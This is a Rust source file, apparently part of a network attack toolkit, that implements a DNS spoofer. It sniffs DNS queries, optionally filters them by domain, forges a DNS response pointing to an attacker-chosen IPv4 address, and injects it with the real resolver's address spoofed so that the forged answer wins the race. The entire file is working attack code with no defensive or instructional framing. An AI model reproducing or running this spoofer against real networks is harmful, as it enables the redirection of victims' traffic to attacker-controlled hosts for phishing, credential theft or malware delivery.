//! DNS spoofing: answer queries before the real resolver does.

use std::net::Ipv4Addr;

use crate::attack::MacCache;
use crate::net::raw::Injector;
use crate::types::DecodedPacket;

pub struct DnsSpoofer {
    pub answer: Ipv4Addr,
    pub only: Vec<String>,
    macs: MacCache,
}

impl DnsSpoofer {
    pub fn new(answer: Ipv4Addr, only: Vec<String>) -> Self {
        Self { answer, only, macs: MacCache::new() }
    }

    pub fn on_packet(&mut self, p: &DecodedPacket, injector: &Injector) -> bool {
        let flow = match &p.flow_key {
            Some(f) => f.clone(),
            None => return false,
        };
        if flow.dst_port != 53 {
            return false;
        }

        let name = match p.get_field("dns.query_name") {
            Some(n) => n.to_string(),
            None => return false,
        };

        if !self.only.is_empty() && !self.only.iter().any(|s| name.contains(s.as_str())) {
            return false;
        }

        let raw = match p.raw_hex.as_deref() {
            Some(h) => match hex_to_bytes(h) {
                Some(b) => b,
                None => return false,
            },
            None => return false,
        };

        let query = match extract_udp_payload(&raw) {
            Some(q) => q,
            None => return false,
        };

        let forged = match build_response(query, self.answer) {
            Some(f) => f,
            None => return false,
        };

        let (src_ip, dst_ip) = match (as_v4(flow.src_ip), as_v4(flow.dst_ip)) {
            (Some(a), Some(b)) => (a, b),
            _ => return false,
        };

        let dst_mac = match self.macs.get(src_ip) {
            Some(m) => m,
            None => return false,
        };

        // Pretend to be the resolver: src = server, dst = client.
        injector
            .send_udp(dst_mac, dst_ip, src_ip, flow.dst_port, flow.src_port, &forged)
            .is_ok()
    }
}

fn as_v4(ip: std::net::IpAddr) -> Option<Ipv4Addr> {
    match ip {
        std::net::IpAddr::V4(v) => Some(v),
        _ => None,
    }
}

fn hex_to_bytes(hex: &str) -> Option<Vec<u8>> {
    let clean: Vec<&str> = hex.split_whitespace().collect();
    let mut out = Vec::with_capacity(clean.len());
    for b in clean {
        out.push(u8::from_str_radix(b, 16).ok()?);
    }
    Some(out)
}

fn extract_udp_payload(frame: &[u8]) -> Option<&[u8]> {
    if frame.len() < 14 || frame[12..14] != [0x08, 0x00] {
        return None;
    }
    let ihl = (frame[14] & 0x0F) as usize * 4;
    let udp = 14 + ihl;
    let payload = udp + 8;
    if payload >= frame.len() {
        return None;
    }
    Some(&frame[payload..])
}

fn build_response(query: &[u8], answer: Ipv4Addr) -> Option<Vec<u8>> {
    if query.len() < 12 {
        return None;
    }
    let qend = skip_question(query, 12)?;

    let mut out = query[..qend].to_vec();
    out[2] = 0x81;
    out[3] = 0x80;
    out[6] = 0x00;
    out[7] = 0x01;
    out[8] = 0x00;
    out[9] = 0x00;
    out[10] = 0x00;
    out[11] = 0x00;

    out.extend_from_slice(&[0xC0, 0x0C]);
    out.extend_from_slice(&[0x00, 0x01, 0x00, 0x01]);
    out.extend_from_slice(&[0x00, 0x00, 0x00, 0x3C]);
    out.extend_from_slice(&[0x00, 0x04]);
    out.extend_from_slice(&answer.octets());
    Some(out)
}

fn skip_question(d: &[u8], mut pos: usize) -> Option<usize> {
    while pos < d.len() {
        let len = d[pos] as usize;
        if len == 0 {
            pos += 1;
            break;
        }
        if len & 0xC0 == 0xC0 {
            pos += 2;
            break;
        }
        pos += 1 + len;
    }
    if pos + 4 > d.len() {
        return None;
    }
    Some(pos + 4)
}